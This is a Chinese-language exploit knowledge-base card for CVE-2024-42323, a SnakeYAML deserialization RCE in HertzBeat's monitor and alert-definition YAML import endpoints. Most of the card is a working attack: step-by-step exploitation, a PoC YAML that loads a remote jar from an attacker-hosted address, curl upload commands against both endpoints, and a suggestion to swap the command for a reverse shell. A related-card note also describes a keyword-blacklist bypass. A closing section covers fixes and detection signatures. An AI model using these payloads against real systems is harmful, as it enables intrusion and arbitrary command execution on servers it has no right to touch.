---
id: web-java-component-hertzbeat-yaml-import-snakeyaml-yaml-payload-rce
title: HertzBeat YAML 导入接口 SnakeYAML 反序列化：监控/告警定义导入的 yaml-payload 远程 Jar 加载链（CVE-2024-42323）
type: scenario
domain: web
path: web/java/component
technique: hertzbeat-yaml-import-snakeyaml-yaml-payload-rce
tags:
- java
- hertzbeat
- snakeyaml
- deserialization
- yaml
- file-upload
- rce
- monitoring
- cve
cve:
- CVE-2024-42323
severity: high
confidence: high
status: verified
affected_versions: < 1.6.0
created: '2026-12-13'
updated: '2026-12-13'
verification:
  verified_by: V1113
  verified_at: '2026-12-13T03:50:10+08:00'
  notes: 已对照原文全文与16张图核对：图05全局搜到YamlImExportServiceImpl与AlertDefineYamlImExportServiceImpl的new Yaml().load(is)，图06 snake_yaml.version=1.33，图07-10 /api/monitors/import经MonitorServiceImpl按.yaml后缀取自imExportServiceMap，图11-12 yaml-payload触发后目标请求yaml-payload.jar 200并弹出计算器，图13-16 /api/alert/defines/import同构链路；控制器参数名为file。affected_versions=< 1.6.0与原文标题明确标注一致，未外推调试环境1.5.0。卡片无比赛名/来源/作者/URL；dedup显示与同CVE的define接口卡为different入口(related)，append_scenario理由成立
url: /docs/web/java/component/web-java-component-hertzbeat-yaml-import-snakeyaml-yaml-payload-rce/
draft: false
kb_aliases:
- HertzBeat 导入 YAML RCE
- /api/monitors/import SnakeYAML
- /api/alert/defines/import 反序列化
- yaml-payload ScriptEngineManager
- CVE-2024-42323 导入接口
---

## 一句话结论

HertzBeat 的监控配置导入（`POST /api/monitors/import`）与告警定义导入（`POST /api/alert/defines/import`）按文件扩展名选择导入实现，YAML 分支的 `parseImport(InputStream)` 直接 `new Yaml().load(is)`；登录用户上传带 `!!javax.script.ScriptEngineManager` 全局标签的 YAML，SnakeYAML 会按标签构造 `ScriptEngineManager`，其构造器通过 ServiceLoader 从攻击者 `URLClassLoader` 加载 `META-INF/services/javax.script.ScriptEngineFactory` 声明的工厂类，触发攻击者 jar 中的静态初始化代码，实现远程命令执行。

## 原理

- **导入功能的实现选择**：`MonitorServiceImpl.importConfig(MultipartFile)` 取 `file.getOriginalFilename()`，按后缀设置类型（`.json`/`.xls(x)`/`.yaml`），`YamlImExportService` 对应扩展名 `.yaml`；随后从 `imExportServiceMap` 取出实现并调用 `importConfig(file.getInputStream())`。告警定义导入在 `AlertDefineServiceImpl` 中同构，映射表为 `alertDefineImExportServiceMap`。
- **危险 sink**：`YamlImExportServiceImpl#parseImport` / `AlertDefineYamlImExportServiceImpl#parseImport` 都是 `Yaml yaml = new Yaml(); return yaml.load(is);`（SnakeYAML 1.33），使用默认 Constructor，允许 `!!全限定类名` 全局标签并按 YAML 结构实例化任意类、注入属性——这是反序列化型 RCE 面，不是简单的配置文件解析。
- **yaml-payload 链**：
  `!!javax.script.ScriptEngineManager [!!java.net.URLClassLoader [[!!java.net.URL ["http://attacker/yaml-payload.jar"]]]]`
  `ScriptEngineManager(ClassLoader)` 构造器会用 `ServiceLoader<ScriptEngineFactory>` 扫描该 ClassLoader 的 `META-INF/services/javax.script.ScriptEngineFactory`；加载并实例化攻击者 jar 中声明的工厂类时，其静态初始化块/构造器执行任意命令。
- **为什么解析失败也能成功**：对象图在 `yaml.load` 阶段就已完成构造，后续把结果映射/转换成业务 DTO（`List<ExportAlertDefineDTO>` 等）失败只影响响应，RCE 副作用已经发生；因此不能以接口报错判断攻击失败，应以出网请求/进程行为为准。
- **前提**：导入接口需要登录态（文章环境用后台管理员登录；原文指出该漏洞“美中不足是需要权限”）；目标需能出网访问攻击者 HTTP 服务以加载远程 jar，或改用本地文件/其他不出网 gadget。

## 触发条件

- 目标为受影响版本（原文标题标注 `< 1.6.0`）的 HertzBeat，manager 服务可达（默认 1157，前端 4200）。
- 持有有效登录态/JWT，可访问导入接口。
- 导入接口按 `.yaml` 后缀走 YAML 解析分支；classpath 中 SnakeYAML 为默认不安全构造器版本。
- 目标可出网访问攻击者的 jar 托管服务（或具备本地加载条件）。

## 利用步骤

1. 准备 yaml-payload：在 `artsploit/yaml-payload` 工程中编写 `Exploit` 类（静态初始化块执行命令），编译后连同 `META-INF/services/javax.script.ScriptEngineFactory`（内容为 `Exploit`）打包为 `yaml-payload.jar`。
2. 用 `python -m http.server <port>` 托管该 jar。
3. 编写 `evil.yaml`，用 `!!javax.script.ScriptEngineManager` + `!!java.net.URLClassLoader` + `!!java.net.URL` 指向 jar。
4. 登录 HertzBeat 获取 token，向 `POST /api/monitors/import` 或 `POST /api/alert/defines/import` 以 multipart 上传 `evil.yaml`（字段名 `file`），携带 `Authorization`。
5. 观察攻击者 HTTP 日志出现 `GET /yaml-payload.jar`；目标侧命令执行（原文以弹出计算器验证）。
6. 若响应为导入成功或 DTO 映射报错均不关键，按出网日志与进程副作用确认；随后可换命令为反弹 shell/写文件。

## PoC

```yaml
!!javax.script.ScriptEngineManager [
  !!java.net.URLClassLoader [[
    !!java.net.URL ["http://192.168.5.164:12345/yaml-payload.jar"]
  ]]
]
```

```bash
# 监控配置导入
curl -s -H "Authorization: Bearer <jwt>" \
     -F "file=@evil.yaml" "http://target:1157/api/monitors/import"

# 告警定义导入（同一 sink 的另一入口）
curl -s -H "Authorization: Bearer <jwt>" \
     -F "file=@evil.yaml" "http://target:1157/api/alert/defines/import"
```

```text
# 攻击者 HTTP 日志（原文实测）
"GET /yaml-payload.jar HTTP/1.1" 200 -
# 目标侧：jar 内 Exploit 静态初始化执行命令（原文弹出计算器）
```

说明：PoC 按原文调用链与 artsploit/yaml-payload 的标准载荷整理，未在本环境复跑；multipart 字段名取自控制器 `MultipartFile file` 参数。

## 变体与关联

- **同 CVE 其他入口**：`/api/apps/define/yml` 的监控类型定义接口用关键字黑名单（`ScriptEngineManager`/`URLClassLoader`）防护，可用 `!!org.springframework.context.support.ClassPathXmlApplicationContext` 远程 Spring XML 绕过，见 `[[web-java-component-hertzbeat-snakeyaml-define-classpathxml-rce]]`；本卡覆盖的是导入接口这条无同类过滤的链路，两端点触发方式与载荷不同。
- **SnakeYAML 其他 gadget**：JNDI setter 类清单、c3p0 `userOverrides`、全写标签绕过 `!!` 黑名单、`file://` 临时 XML 不出网变体等，见 `[[web-java-deser-snakeyaml-jndi-setter-gadget-inventory]]`、`[[web-java-deser-snakeyaml-full-tag-c3p0-useroverrides]]`。
- **同产品其他面**：`[[web-java-component-hertzbeat-h2-jdbc-url-bypass-rce]]`、`[[web-java-component-hertzbeat-jmx-url-stub-deserialization-rce]]`。
- 边界：目标不出网且无本地 gadget 时远程 jar 链失败；升级到 1.6.0 或改用 `SafeConstructor`/类型白名单后失效；未登录不可用。

## 检测与防御

- 修复：升级到 1.6.0+；YAML 解析使用 `SafeConstructor` 或显式类型白名单，禁止 `!!` 全局标签，只允许业务 DTO 类型。
- 检测：导入接口的 YAML 内容中出现 `!!`、`ScriptEngineManager`、`URLClassLoader`、外部 `http(s)://` 地址；目标向外部拉取 `.jar`；上传请求伴随异常进程派生；导入接口返回解析错误但目标产生外连/子进程。
- 加固：后台强口令与最小暴露面；限制服务出网；对模板/告警配置导入做审计与内容校验；登录态与接口操作留痕。
